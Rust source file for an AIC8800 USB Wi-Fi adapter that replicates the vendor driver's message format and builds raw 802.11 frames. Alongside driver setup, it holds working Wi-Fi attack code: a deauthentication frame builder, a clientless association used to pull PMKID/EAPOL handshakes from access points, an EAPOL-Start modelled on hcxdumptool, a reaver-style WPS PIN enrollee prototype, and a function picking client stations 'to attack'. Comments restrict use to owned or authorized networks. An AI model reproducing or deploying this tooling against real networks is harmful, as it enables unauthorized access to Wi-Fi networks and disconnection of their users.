#![allow(dead_code, unused_variables)]
// AIC8800 stack bring-up over WinUSB (rusb).
// Replicates the aicwf_set_cmd_tx Linux driver format.
// Solo redes propias/autorizadas: prints real chip responses via EP0x81.
//
// NOTE: Device firmware must be loaded first (vendor driver + power cycle + rebind).
// Without firmware, EP0x02 writes succeed but no CFM responses arrive.
//
// Task ids (enum task_id from lmac_msg.h): TASK_MM=0, TASK_DBG=1, TASK_SCAN=2, TASK_SCANU=4, TASK_ME=5.
// Message id = (task << 10) + index within the task enum.
use rusb::{Context, DeviceHandle, UsbContext};
use std::sync::atomic::{AtomicU16, AtomicU8, Ordering};
use std::time::{Duration, Instant};

mod wps_proto;
use wps_proto::*;

const VID: u16 = 0xA69C;
// 8D80 = ROM/bootloader (aqui SI acepta bulk: es el que descarga firmware)
// 8D83 = firmware en RAM (IPC rwnx: MM/SCAN/ME, RX por EP0x81)
const PID_ROM: u16 = 0x8D80;
const PID_FW: u16 = 0x8D83;
// Endpoints: el ROM (8D80) usa 0x01 OUT / 0x82 IN; el firmware (8D83) 0x02/0x81.
// Se fijan al abrir el dispositivo (ver set_endpoints_from_descriptor).
static EP_OUT: AtomicU8 = AtomicU8::new(0x02);
static EP_IN: AtomicU8 = AtomicU8::new(0x81);
static EP_OUT_MAX_PACKET: AtomicU16 = AtomicU16::new(0);
static EP_DATA_OUT: AtomicU8 = AtomicU8::new(0x01);
static EP_DATA_OUT_MAX_PACKET: AtomicU16 = AtomicU16::new(0);

fn ep_out() -> u8 { EP_OUT.load(Ordering::Relaxed) }
fn ep_in() -> u8 { EP_IN.load(Ordering::Relaxed) }
fn ep_data_out() -> u8 { EP_DATA_OUT.load(Ordering::Relaxed) }

fn preferred_bulk_out(
    rom_ep: Option<(u8, u16)>,
    runtime_msg_ep: Option<(u8, u16)>,
    fallback_ep: Option<(u8, u16)>,
) -> (u8, u16) {
    // La carga/IPC del D80 medido usa EP0x02; EP0x01 pertenece a otro pipe
    // y devuelve timeout aunque el descriptor lo anuncie.
    runtime_msg_ep.or(fallback_ep).or(rom_ep).unwrap_or((0x02, 0))
}

fn needs_zero_packet(len: usize, max_packet: u16) -> bool {
    max_packet != 0 && len != 0 && len % max_packet as usize == 0
}

/// Toma los endpoints bulk reales del descriptor de la configuracion activa.
fn set_endpoints_from_descriptor(h: &DeviceHandle<Context>) {
    // OJO: rusb::config_descriptor(i) usa el INDICE (0-based), no el bConfigurationValue.
    let Ok(cd) = h.device().config_descriptor(0) else { return };
    let mut out_rom: Option<(u8, u16)> = None;
    let mut out_runtime_msg: Option<(u8, u16)> = None;
    let mut out_fallback: Option<(u8, u16)> = None;
    let mut in_fallback: Option<u8> = None;
    for itf in cd.interfaces() {
        for de in itf.descriptors() {
            for ep in de.endpoint_descriptors() {
                if ep.transfer_type() == rusb::TransferType::Bulk {
                    match ep.direction() {
                        rusb::Direction::Out => {
                            let endpoint = (ep.address(), ep.max_packet_size());
                            out_fallback.get_or_insert(endpoint);
                            if ep.address() == 0x01 { out_rom = Some(endpoint); }
                            if ep.address() == 0x02 { out_runtime_msg = Some(endpoint); }
                        }
                        rusb::Direction::In => { in_fallback.get_or_insert(ep.address()); }
                    }
                }
            }
        }
    }
    // Captura vendor: 8D80 ROM usa EP1/82; 8D83 tiene EP1 data y EP2 IPC/81.
    // El loader ROM necesita EP1; el firmware activo usa su message pipe EP2.
    let (out_ep, out_max_packet) =
        preferred_bulk_out(out_rom, out_runtime_msg, out_fallback);
    EP_OUT.store(out_ep, Ordering::Relaxed);
    EP_OUT_MAX_PACKET.store(out_max_packet, Ordering::Relaxed);
    if let Some(in_ep) = in_fallback {
        EP_IN.store(in_ep, Ordering::Relaxed);
    }
    // AIC fullmac separa data TX (EP1) de IPC/cmd (EP2). No mezclar.
    let (data_ep, data_mps) = out_rom.or(out_fallback).unwrap_or((0x01, 0));
    EP_DATA_OUT.store(data_ep, Ordering::Relaxed);
    EP_DATA_OUT_MAX_PACKET.store(data_mps, Ordering::Relaxed);
}

const DRV_TASK_ID: u16 = 100;

const fn first_msg(task: u16) -> u16 { task << 10 }
const TASK_MM: u16 = 0;
const TASK_DBG: u16 = 1;
const TASK_SCANU: u16 = 4;
const TASK_ME: u16 = 5;

const MM_RESET_REQ: u16 = first_msg(TASK_MM) + 0;
const MM_RESET_CFM: u16 = first_msg(TASK_MM) + 1;
const MM_START_REQ: u16 = first_msg(TASK_MM) + 2;
const MM_START_CFM: u16 = first_msg(TASK_MM) + 3;
const MM_VERSION_REQ: u16 = first_msg(TASK_MM) + 4;
const MM_VERSION_CFM: u16 = first_msg(TASK_MM) + 5;
const MM_ADD_IF_REQ: u16 = first_msg(TASK_MM) + 6;
const MM_ADD_IF_CFM: u16 = first_msg(TASK_MM) + 7;
const MM_SET_FILTER_REQ: u16 = first_msg(TASK_MM) + 14;
const MM_SET_CHANNEL_REQ: u16 = first_msg(TASK_MM) + 16;
const MM_SET_PS_MODE_REQ: u16 = first_msg(TASK_MM) + 49;
const MM_SET_COEX_REQ: u16 = first_msg(TASK_MM) + 101;
const MM_SET_COEX_CFM: u16 = first_msg(TASK_MM) + 102;
const MM_SET_RF_CALIB_REQ: u16 = first_msg(TASK_MM) + 105;
const MM_SET_RF_CALIB_CFM: u16 = first_msg(TASK_MM) + 106;
const MM_GET_MAC_ADDR_REQ: u16 = first_msg(TASK_MM) + 115;
const MM_GET_MAC_ADDR_CFM: u16 = first_msg(TASK_MM) + 116;
const MM_SET_TXPWR_IDX_LVL_REQ: u16 = first_msg(TASK_MM) + 119;
const MM_SET_TXPWR_IDX_LVL_CFM: u16 = first_msg(TASK_MM) + 120;
const MM_SET_TXPWR_OFST_REQ: u16 = first_msg(TASK_MM) + 121;
const MM_SET_STACK_START_REQ: u16 = first_msg(TASK_MM) + 123;
const MM_SET_STACK_START_CFM: u16 = first_msg(TASK_MM) + 124;
const MM_GET_FW_VERSION_REQ: u16 = first_msg(TASK_MM) + 128;
const MM_GET_FW_VERSION_CFM: u16 = first_msg(TASK_MM) + 129;
const MM_GET_WIFI_DISABLE_REQ: u16 = first_msg(TASK_MM) + 132;
const MM_SET_TXPWR_LVL_ADJ_REQ: u16 = first_msg(TASK_MM) + 137;
const MM_BCN_CHANGE_REQ: u16 = first_msg(TASK_MM) + 63;
const MM_BCN_CHANGE_CFM: u16 = first_msg(TASK_MM) + 64;

// DBG message ids (LMAC_FIRST_MSG(TASK_DBG) = TASK_DBG << 10)
const DBG_MEM_BLOCK_WRITE_REQ: u16 = first_msg(TASK_DBG) + 11;
const DBG_MEM_BLOCK_WRITE_CFM: u16 = first_msg(TASK_DBG) + 12;
const DBG_START_APP_REQ: u16 = first_msg(TASK_DBG) + 13;
const DBG_START_APP_CFM: u16 = first_msg(TASK_DBG) + 14;
const DBG_MEM_READ_REQ: u16 = first_msg(TASK_DBG) + 0;
const DBG_MEM_READ_CFM: u16 = first_msg(TASK_DBG) + 1;
const DBG_MEM_WRITE_REQ: u16 = first_msg(TASK_DBG) + 2;
const DBG_MEM_WRITE_CFM: u16 = first_msg(TASK_DBG) + 3;
const DBG_MEM_MASK_WRITE_REQ: u16 = first_msg(TASK_DBG) + 17;
const DBG_MEM_MASK_WRITE_CFM: u16 = first_msg(TASK_DBG) + 18;

// Firmware LMAC del D80 U02/U03 (lo que sube aicfw_download_fw_8800d80) y
// registro del chip id que el bootloader expone para confirmar que habla bulk.
const FW_FMAC_BASE: u32 = 0x0012_0000;
const REG_CHIP_ID: u32 = 0x4050_0000;
const REG_WDG_STOP: u32 = 0x7000_1408;

const ME_CONFIG_MONITOR_REQ: u16 = first_msg(TASK_ME) + 17;
const ME_CONFIG_REQ: u16 = first_msg(TASK_ME);
const ME_CONFIG_CFM: u16 = first_msg(TASK_ME) + 1;
const ME_CHAN_CONFIG_REQ: u16 = first_msg(TASK_ME) + 2;
const ME_CHAN_CONFIG_CFM: u16 = first_msg(TASK_ME) + 3;
const TASK_SM: u16 = 6;
const MM_CHAN_CTXT_ADD_REQ: u16 = first_msg(TASK_MM) + 51;
const MM_CHAN_CTXT_ADD_CFM: u16 = first_msg(TASK_MM) + 52;
const MM_CHAN_CTXT_LINK_REQ: u16 = first_msg(TASK_MM) + 55;
const MM_CHAN_CTXT_LINK_CFM: u16 = first_msg(TASK_MM) + 56;
const SM_CONNECT_REQ: u16 = first_msg(TASK_SM) + 0;
const SM_CONNECT_CFM: u16 = first_msg(TASK_SM) + 1;
const SM_CONNECT_IND: u16 = first_msg(TASK_SM) + 2;
const SCANU_START_CFM_ADDTIONAL: u16 = first_msg(TASK_SCANU) + 9;
const SCANU_START_REQ: u16 = first_msg(TASK_SCANU);

const VIF_STA: u8 = 0;
const VIF_MON: u8 = 4;
const RX_HRL: usize = 60;
// Buffer de un URB RX. El driver vendor usa URBs agregados de hasta
// `AICWF_USB_AGGR_MAX_PKT_SIZE` = 2048*10 = 20480 B (`aicwf_usb.h`, sin
// CONFIG_PLATFORM_HI); con 16384 los URBs llenos se truncaban.
const RX_URB_BUF: usize = 32768;

const STA_M: [u8; 6] = [0x00, 0x1D, 0x43, 0x10, 0x0E, 0x69];
const MON_M: [u8; 6] = [0x00, 0x1D, 0x43, 0x10, 0x0E, 0x6A];

// AIC fullmac data TX (NO es mensaje LMAC `build_msg`):
//   u16 pkt_len | u16 flags=0x0011 | u32 0 | u16 id | u16 dest | u16 src | u16 param_len
// para IPC; los datos 802.11 usan USB data + `struct txdesc_api`.
// Medido en Linux `aicwf_usb_bus_txdata`:
//   usb_header[4] + sizeof(txdesc_api) + raw 802.11 + pad4,
//   usb_header[2]=0x01 (data), `URB_ZERO_PACKET`.
const AIC_TXDESC_LEN: usize = 28;
const AIC_USB_TYPE_DATA: u8 = 0x01;
const AIC_USB_TYPE_DATA_CFM: u8 = 0x12;
const AIC_TX_ALIGNMENT: usize = 4;
const TXU_CNTRL_MGMT: u16 = 1 << 3;
const TXU_CNTRL_MGMT_ROBUST: u16 = 1 << 7;
// Linux `rwnx_txq_unk_vif_init`: los mgmt van por RWNX_HWQ_VO (3).
const AIC_HWQ_VO: u8 = 3;
// `status_desc_addr` en frames raw: bit30 = fixed_rate, bits[10:0] = rate_config.
// rate_config = format(11) | bw(7) | mcs(0). NON_HT + BW20 + idx4 = 6 Mbps OFDM
// (idx0 es 1 Mbps CCK y NO es valido en 5 GHz).
const AIC_TXSTATUS_FIXED_RATE: u32 = 1 << 30;
const AIC_TXSTATUS_NEED_CFM: u32 = 1 << 31;
const AIC_RATE_6M_20MHZ: u32 = 4;

/// `status_desc_addr` para TX crudo del probe WPS. En 2,4 GHz el rate automatico
/// del firmware es valido y se mantiene el camino probado (solo NEED_CFM). En
/// 5 GHz sin entrada de estacion el automatico puede elegir CCK (invalido en
/// 5 GHz): se fuerza 6M OFDM. `force_fixed` reproduce el knob
/// AIC_WPS_DATA_FIXED (data fija sin CFM como antes).
fn wps_tx_status(freq: u16, force_fixed: bool, need_cfm: bool) -> u32 {
    let mut s = 0u32;
    if need_cfm { s |= AIC_TXSTATUS_NEED_CFM; }
    if freq > 3000 || force_fixed { s |= AIC_TXSTATUS_FIXED_RATE | AIC_RATE_6M_20MHZ; }
    s
}

fn build_msg(id: u16, dest: u16, src: u16, params: &[u8]) -> Vec<u8> {
    // Formato MEDIDO contra el driver del vendor (USBPcap):
    //   u16 len (= total-4) | u16 flags=0x0011 | u32 0 |
    //   u16 id | u16 dest | u16 src | u16 param_len | params
    // Antes se escribia param_len en 4 bytes -> paquetes 2 B mas largos que su
    // propio campo len y el ROM los rechazaba (write Timeout).
    let plen = params.len() as u16;
    let m_len = 16u32 + plen as u32;
    let mut b = Vec::with_capacity(m_len as usize);
    b.extend_from_slice(&((m_len - 4) as u16).to_le_bytes());
    b.extend_from_slice(&[0x11, 0x00]);
    b.extend_from_slice(&[0u8; 4]);
    b.extend_from_slice(&id.to_le_bytes());
    b.extend_from_slice(&dest.to_le_bytes());
    b.extend_from_slice(&src.to_le_bytes());
    b.extend_from_slice(&plen.to_le_bytes());
    b.extend_from_slice(params);
    b
}

fn build_aic_txdesc(packet_len: u16, vif_idx: u8, staid: u8, status_desc_addr: u32,
                    flags: u16) -> Vec<u8> {
    // `struct txdesc_api { struct hostdesc host; }`, FULLMAC hostdesc, sin
    // CONFIG_RWNX_MUMIMO_TX/AGG_TX: 28 bytes. `eth_*` queda a cero para raw 802.11 mgmt.
    let mut d = Vec::with_capacity(AIC_TXDESC_LEN);
    d.extend_from_slice(&packet_len.to_le_bytes()); // u16 packet_len
    d.extend_from_slice(&0u16.to_le_bytes());      // u16 flags_ext
    d.extend_from_slice(&status_desc_addr.to_le_bytes()); // u32 status_desc_addr
    d.extend_from_slice(&[0u8; 6]);                // eth_dest_addr
    d.extend_from_slice(&[0u8; 6]);                // eth_src_addr
    d.extend_from_slice(&0u16.to_le_bytes());      // ethertype
    d.push(AIC_HWQ_VO);                            // ac = hw_queue (VO para mgmt)
    d.push(0xFF);                                  // tid = no QoS
    d.push(vif_idx);                               // vif_idx
    d.push(staid);                                 // staid
    d.extend_from_slice(&flags.to_le_bytes());     // u16 flags
    d
}

fn build_aic_data_packet(frame: &[u8], vif_idx: u8, staid: u8, status_desc_addr: u32,
                         flags: u16) -> Vec<u8> {
    let mut body = build_aic_txdesc(frame.len() as u16, vif_idx, staid, status_desc_addr, flags);
    body.extend_from_slice(frame);
    let pad = (AIC_TX_ALIGNMENT - (body.len() % AIC_TX_ALIGNMENT)) % AIC_TX_ALIGNMENT;
    body.extend(std::iter::repeat(0u8).take(pad));
    let buf_len = 4 + body.len();
    let mut out = Vec::with_capacity(buf_len);
    out.push((buf_len & 0xff) as u8);
    out.push(((buf_len >> 8) & 0x0f) as u8);
    out.push(AIC_USB_TYPE_DATA);
    out.push(0);
    out.extend_from_slice(&body);
    out
}

static TX_SEQ: AtomicU16 = AtomicU16::new(0);

/// Sequence Control (fragment 0) con Sequence Number creciente por trama.
/// El firmware no reescribe la secuencia en TX crudo: si todos los
/// EAPOL/mgmt salen con seq=0, el AP los descarta como duplicados.
fn seq_ctl_for(seq: u16) -> [u8; 2] {
    ((seq & 0x0FFF) << 4).to_le_bytes()
}

fn next_tx_seq_ctl() -> [u8; 2] {
    seq_ctl_for(TX_SEQ.fetch_add(1, Ordering::Relaxed))
}

fn build_aic_mgmt_frame(fc: u16, da: [u8; 6], sa: [u8; 6], bssid: [u8; 6],
                        body: &[u8]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + body.len());
    f.extend_from_slice(&fc.to_le_bytes());
    f.extend_from_slice(&0u16.to_le_bytes()); // duration
    f.extend_from_slice(&da);
    f.extend_from_slice(&sa);
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&next_tx_seq_ctl()); // seq ctl
    f.extend_from_slice(body);
    f
}

fn build_aic_deauth_frame(bssid: [u8; 6], da: [u8; 6], reason: u16) -> Vec<u8> {
    build_aic_mgmt_frame(0x00C0, da, bssid, bssid, &reason.to_le_bytes())
}

/// Association request (WPA2-PSK/CCMP) para asociacion clientless: el AP debe
/// responder y mandar EAPOL M1 (con PMKID si lo soporta) sin cliente real.
fn build_aic_assoc_req(bssid: [u8; 6], sta: [u8; 6], ssid: &[u8], rsn: Option<&[u8]>) -> Vec<u8> {
    let mut body = Vec::with_capacity(64 + ssid.len());
    body.extend_from_slice(&0x0431u16.to_le_bytes()); // ESS + Privacy + ShortPreamble
    body.extend_from_slice(&10u16.to_le_bytes());     // listen interval
    body.push(0); body.push(ssid.len().min(32) as u8);
    body.extend_from_slice(&ssid[..ssid.len().min(32)]);
    let rates = [0x82u8, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24];
    body.push(1); body.push(rates.len() as u8); body.extend_from_slice(&rates);
    let erates = [0x30u8, 0x48, 0x60, 0x6c];
    body.push(50); body.push(erates.len() as u8); body.extend_from_slice(&erates);
    // RSN: version 1, group CCMP, pairwise CCMP, AKM PSK, caps 0 (o el del AP)
    let generic: [u8; 20] = [0x01,0x00, 0x00,0x0f,0xac,0x04, 0x01,0x00, 0x00,0x0f,0xac,0x04,
                             0x01,0x00, 0x00,0x0f,0xac,0x02, 0x00,0x00];
    let rsn_ie = rsn.unwrap_or(&generic);
    body.push(48); body.push(rsn_ie.len().min(255) as u8); body.extend_from_slice(rsn_ie);
    build_aic_mgmt_frame(0x0000, bssid, sta, bssid, &body)
}

/// IE WPS de (Re)Association Request de un enrollee estandar (hostap
/// `wps_build_assoc_req_ie(WPS_REQ_ENROLLEE)`): IE completo `DD len 00 50 F2 04`
/// + Version(0x104A)=1.0 + Request Type(0x103A)=Enrollee(1) + WFA VendorExt
/// (0x1049, Version2=2.0). El IE que anuncia el AP en su beacon NO sirve aqui
/// (es el del registrador).
/// IE WPS completo para AssocReq (cont.208-215): 0x1041/1044/1047/1054/
/// 1011/103C/1008, sin 0x104A. El minimo 0x104A/103A con VendorExt (IE
/// estandar de hostap, 26 B) circula pero en sagemcomDEF0 rompe la asociacion
/// (raw_assoc assoc_ok=false, cont.245), igual que el minimo 0x104A/1044.
/// Este IE si dio assoc_ok OTA. El UUID-E es determinista por STA.
fn build_wps_assoc_req_ie_full(sta: [u8; 6]) -> Vec<u8> {
    let mut uuid_e = [0u8; 16];
    {
        use sha2::{Digest, Sha256};
        let mut h = Sha256::new();
        h.update(sta);
        h.update(b"UIFIPILL-WPS-ASSOC");
        uuid_e.copy_from_slice(&h.finalize()[..16]);
    }
    let mut attrs = Vec::new();
    let mut put = |tag: u16, val: &[u8]| {
        attrs.extend_from_slice(&tag.to_be_bytes());
        attrs.extend_from_slice(&(val.len() as u16).to_be_bytes());
        attrs.extend_from_slice(val);
    };
    put(0x1041, &[0x00]); // Selected Registrar = false
    put(0x1044, &[0x01]); // WPS State not configured
    put(0x1047, &uuid_e); // UUID-E (determinista por STA)
    put(0x1054, &[0x00, 0x01, 0x00, 0x50, 0xF2, 0x04, 0x00, 0x01]); // PrimaryDevType Computer/PC
    put(0x1011, b"UIFIPILL"); // DeviceName
    put(0x103C, &[0x03]); // RFBands 2.4+5
    put(0x1008, &0x0104u16.to_be_bytes()); // ConfigMethods LABEL|KEYPAD
    let mut ie = Vec::with_capacity(6 + attrs.len());
    ie.push(221);
    ie.push((4 + attrs.len()) as u8);
    ie.extend_from_slice(&[0x00, 0x50, 0xF2, 0x04]);
    ie.extend_from_slice(&attrs);
    ie
}

fn build_wps_assoc_req_ie_enrollee() -> Vec<u8> {
    let mut attrs = Vec::with_capacity(20);
    attrs.extend_from_slice(&wps_attr(0x104A, &[0x10]));
    attrs.extend_from_slice(&wps_attr(0x103A, &[0x01]));
    attrs.extend_from_slice(&wps_attr(0x1049, &[0x00, 0x37, 0x2A, 0x00, 0x01, 0x20]));
    let mut ie = Vec::with_capacity(6 + attrs.len());
    ie.push(221);
    ie.push((4 + attrs.len()) as u8);
    ie.extend_from_slice(&[0x00, 0x50, 0xF2, 0x04]);
    ie.extend_from_slice(&attrs);
    ie
}

/// Knob opt-in del IE WPS de AssocReq: por defecto el IE completo (asocia OTA
/// en los APs medidos); con `AIC_WPS_IE_STD=1` (o flag) el minimo estandar
/// de hostap (Version 0x104A + RequestType 0x103A + VendorExt). Se deja
/// opt-in porque en sagemcomDEF0 el minimo rompio la asociacion.
fn wps_assoc_ie_std_requested() -> bool {
    std::env::var("AIC_WPS_IE_STD").map(|v| v != "0").unwrap_or(false)
        || std::path::Path::new(r"C:\Users\Public\aic_wps_ie_std.flag").exists()
}

fn select_wps_assoc_ie(std: bool, sta: [u8; 6]) -> Vec<u8> {
    if std {
        build_wps_assoc_req_ie_enrollee()
    } else {
        build_wps_assoc_req_ie_full(sta)
    }
}

/// Acepta un IE completo (`DD len 00 50 F2 04 ...`) o solo su payload y
/// devuelve el payload sin cabeceras IE (evita el doble `DD len` historico).
fn wps_ie_payload(mut ie: &[u8]) -> &[u8] {
    while ie.len() >= 2 && ie[0] == 221 && ie[1] as usize == ie.len() - 2 {
        ie = &ie[2..];
    }
    ie
}

fn build_aic_assoc_req_wps_ie(bssid: [u8; 6], sta: [u8; 6], ssid: &[u8], rsn: Option<&[u8]>,
                              wps_ie: &[u8]) -> Vec<u8> {
    let mut body = Vec::with_capacity(96 + ssid.len());
    body.extend_from_slice(&0x0431u16.to_le_bytes());
    body.extend_from_slice(&10u16.to_le_bytes());
    body.push(0); body.push(ssid.len().min(32) as u8);
    body.extend_from_slice(&ssid[..ssid.len().min(32)]);
    let rates = [0x82u8, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24];
    body.push(1); body.push(rates.len() as u8); body.extend_from_slice(&rates);
    let erates = [0x30u8, 0x48, 0x60, 0x6c];
    body.push(50); body.push(erates.len() as u8); body.extend_from_slice(&erates);
    let generic: [u8; 20] = [0x01,0x00, 0x00,0x0f,0xac,0x04, 0x01,0x00, 0x00,0x0f,0xac,0x04,
                             0x01,0x00, 0x00,0x0f,0xac,0x02, 0x00,0x00];
    let rsn_ie = rsn.unwrap_or(&generic);
    body.push(48); body.push(rsn_ie.len().min(255) as u8); body.extend_from_slice(&rsn_ie);
    let payload = wps_ie_payload(wps_ie);
    let n = payload.len().min(255);
    body.push(221); body.push(n as u8);
    body.extend_from_slice(&payload[..n]);
    build_aic_mgmt_frame(0x0000, bssid, sta, bssid, &body)
}

/// EAPOL-Start (trama data ToDS) para SOLICITAR el M1/PMKID al AP tras asociar:
/// hcxdumptool lo hace porque algunos APs no inician el 4-way (ni dan PMKID)
/// de forma voluntaria y solo responden a un EAPOL-Start.
fn build_aic_eapol_start(bssid: [u8; 6], sta: [u8; 6]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + 8 + 4);
    f.extend_from_slice(&0x0108u16.to_le_bytes()); // type=data, ToDS=1
    f.extend_from_slice(&0u16.to_le_bytes());      // duration
    f.extend_from_slice(&bssid);                   // addr1 (RA/DA)
    f.extend_from_slice(&sta);                     // addr2 (TA/SA)
    f.extend_from_slice(&bssid);                   // addr3 (DA)
    f.extend_from_slice(&next_tx_seq_ctl());       // seq ctl
    f.extend_from_slice(&[0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e]); // LLC/SNAP EAPOL
    f.extend_from_slice(&[0x02, 0x01, 0x00, 0x00]); // ver 2, type 1 (Start), len 0
    f
}

// ── Prototipo WPS enrollee PIN (reapertura D-04 acordada) ──────────────────
// Flujo moderno (hostap wps_enrollee): M1 enrollee → M2 registrador
// (PubKeyR+RegistrarNonce) → derivación DH/KDK → M3 (E-Hash1/2 +
// Authenticator) → M4 (veredicto). Transporte EAP Expanded/WFA sobre
// EAPOL, como reaver. Solo redes propias/autorizadas; un intento.

// Protocolo WPS (DH/KDF/TLV/M1) movido a wps_proto.rs (E0-46 F1); la sonda usa EnrolleeSession.

/// Trama 802.11 data ToDS + SNAP + 802.1X alrededor de un cuerpo EAP.
fn build_aic_eap_frame(bssid: [u8; 6], sta: [u8; 6], eap: &[u8]) -> Vec<u8> {
    let mut f = Vec::with_capacity(24 + 8 + 4 + eap.len());
    f.extend_from_slice(&0x0108u16.to_le_bytes()); // data, ToDS=1
    f.extend_from_slice(&0u16.to_le_bytes());
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&sta);
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&next_tx_seq_ctl());
    f.extend_from_slice(&[0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e]);
    f.extend_from_slice(&[0x02, 0x00]); // 802.1X ver2, tipo packet
    f.extend_from_slice(&(eap.len() as u16).to_be_bytes());
    f.extend_from_slice(eap);
    f
}

/// Localiza el cuerpo EAP en una trama data; devuelve (code, id, type, off_body)
/// donde off_body es el inicio tras el byte de tipo EAP.
fn parse_eapol_eap(f: &[u8], fc: u16) -> Option<(u8, u8, u8, usize)> {
    let sub = (fc >> 4) & 0xf;
    let mut hlen = 24usize;
    if (fc & 0x0300) == 0x0300 { hlen += 6; } // ToDS+FromDS: addr4
    if sub >= 8 { hlen += 2; } // QoS
    if (fc & 0x8000) != 0 { hlen += 4; } // Order: HT Control
    if f.len() < hlen + 12 { return None; }
    if f[hlen..hlen + 8] != [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e] { return None; }
    // EAPOL type debe ser EAP-Packet (0). Ignora Key(3)/Start(1)/Logoff(2).
    if f[hlen + 9] != 0 { return None; }
    let dlen = u16::from_be_bytes([f[hlen + 10], f[hlen + 11]]) as usize;
    let eoff = hlen + 12;
    if dlen < 5 || eoff + 4 > f.len() { return None; }
    Some((f[eoff], f[eoff + 1], f[eoff + 4], eoff + 5))
}

/// Extrae el RSN IE (id 48) de un beacon/probe response.
fn parse_rsn_ie(f: &[u8]) -> Option<Vec<u8>> {
    if f.len() < 36 { return None; }
    let ies = &f[36..];
    let mut i = 0usize;
    while i + 2 <= ies.len() {
        let id = ies[i];
        let l = ies[i + 1] as usize;
        let end = (i + 2 + l).min(ies.len());
        if id == 48 { return Some(ies[i + 2..end].to_vec()); }
        i = end;
    }
    None
}

/// Capacidades RSN (bit6 MFPR / bit7 MFPC) del IE 48 ya sin id/len.
fn rsn_caps(ie: &[u8]) -> Option<u16> {
    if ie.len() < 6 { return None; }
    let mut i = 2usize; // version
    i += 4;            // group cipher
    if i + 2 > ie.len() { return None; }
    let pc = u16::from_le_bytes([ie[i], ie[i + 1]]) as usize;
    i += 2 + pc * 4;
    if i + 2 > ie.len() { return None; }
    let ac = u16::from_le_bytes([ie[i], ie[i + 1]]) as usize;
    i += 2 + ac * 4;
    if i + 2 > ie.len() { return None; }
    Some(u16::from_le_bytes([ie[i], ie[i + 1]]))
}

/// Selectores AKM del RSN IE (el último byte del OUI 00:0f:ac:XX):
/// 2 = PSK, 8 = SAE, 1 = 802.1X, 5 = 802.1X-SHA256, 9 = OWE, 4 = FT-PSK…
/// Sirve para no prometer un 4-way PSK si el AP anuncia SAE.
fn rsn_akms(ie: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    if ie.len() < 8 { return out; }
    let mut i = 2usize + 4; // version + group cipher
    if i + 2 > ie.len() { return out; }
    let pc = u16::from_le_bytes([ie[i], ie[i + 1]]) as usize;
    i += 2 + pc * 4;
    if i + 2 > ie.len() { return out; }
    let ac = u16::from_le_bytes([ie[i], ie[i + 1]]) as usize;
    i += 2;
    for _ in 0..ac {
        if i + 4 > ie.len() { break; }
        if ie[i] == 0x00 && ie[i + 1] == 0x0f && ie[i + 2] == 0xac {
            out.push(ie[i + 3]);
        }
        i += 4;
    }
    out
}

/// (M1, M2, M3) a partir del Key Info de un EAPOL-Key.
/// ACK=bit7, MIC=bit8, Install=bit6. El MIC es 0x0100; 0x0008 es "Key Type"
/// (pairwise) y NO debe usarse para clasificar (bug histórico: M1 contado como M3).
fn eapol_key_kind(ki: u16) -> (bool, bool, bool) {
    let ack = (ki & 0x0080) != 0;
    let mic = (ki & 0x0100) != 0;
    let install = (ki & 0x0040) != 0;
    (ack && !mic && !install, !ack && mic, ack && mic)
}

fn target_m1_m2_observed(m1_client: u32, m2_client: u32) -> bool {
    m1_client > 0 && m2_client > 0
}

/// 1.0.108: candidatos a atacar en orden (ya ordenados por nº de tramas):
/// el forzado si lo hay; si no, hasta 3. Antes solo el #1: si era un STA
/// dormido o con MAC aleatorizada, el intento se quemaba sin probar al
/// cliente real que también estaba en la lista.
fn pick_targets(cands: &[([u8; 6], u32)], forced: Option<[u8; 6]>) -> Vec<([u8; 6], u32)> {
    if let Some(m) = forced {
        return vec![(m, cands.iter().find(|(c, _)| *c == m).map(|e| e.1).unwrap_or(0))];
    }
    cands.iter().take(3).copied().collect()
}

/// (tipo EAPOL, keyinfo) de una trama 802.11 data completa, si lleva EAPOL-Key.
/// Header calculado por FC: QoS +2, ToDS+FromDS +6, Order +4.
fn eapol_key(f: &[u8], fc: u16) -> Option<(u8, u16)> {
    if (fc >> 2) & 3 != 2 { return None; }
    let sub = (fc >> 4) & 0xf;
    let mut h = 24usize;
    if sub & 0x8 != 0 { h += 2; }
    if (fc & 0x0300) == 0x0300 { h += 6; }
    if (fc & 0x8000) != 0 { h += 4; }
    if f.len() < h + 15 { return None; }
    if f[h..h + 8] != [0xaa, 0xaa, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8e] { return None; }
    let e = h + 8;
    let etype = f[e + 1];
    let ki = u16::from_be_bytes([f[e + 5], f[e + 6]]);
    Some((etype, ki))
}

fn build_aic_probe_req(bssid: [u8; 6], sa: [u8; 6], ssid: &[u8]) -> Vec<u8> {
    let mut body = Vec::with_capacity(2 + ssid.len() + 6);
    body.push(0); // SSID IE
    body.push(ssid.len().min(32) as u8);
    body.extend_from_slice(&ssid[..ssid.len().min(32)]);
    body.extend_from_slice(&[1, 4, 0x82, 0x84, 0x8b, 0x96]); // rates basic 1/2/5.5/11
    build_aic_mgmt_frame(0x0040, bssid, sa, bssid, &body)
}

fn build_aic_action_frame(bssid: [u8; 6], sa: [u8; 6]) -> Vec<u8> {
    // Spectrum Management / Measurement Request (categoria 0, accion 0).
    // Cualquier mgmt unicast valida recibe ACK de MAC; este subtipo (0xd0)
    // ademas dispara `need_cfm` en el firmware (igual que Linux).
    build_aic_mgmt_frame(0x00D0, bssid, sa, bssid, &[0, 0, 0, 0, 0])
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct AicTxCfm {
    status: u32,
    used_idx: u32,
}

impl AicTxCfm {
    fn tx_done(self) -> bool {
        // Linux `union rwnx_hw_txstatus`: bit0 tx_done; status==0 -> tx_done=1.
        self.status == 0 || (self.status & 0x1) != 0
    }
    fn retry_required(self) -> bool { (self.status & 0x2) != 0 }
    fn sw_retry_required(self) -> bool { (self.status & 0x4) != 0 }
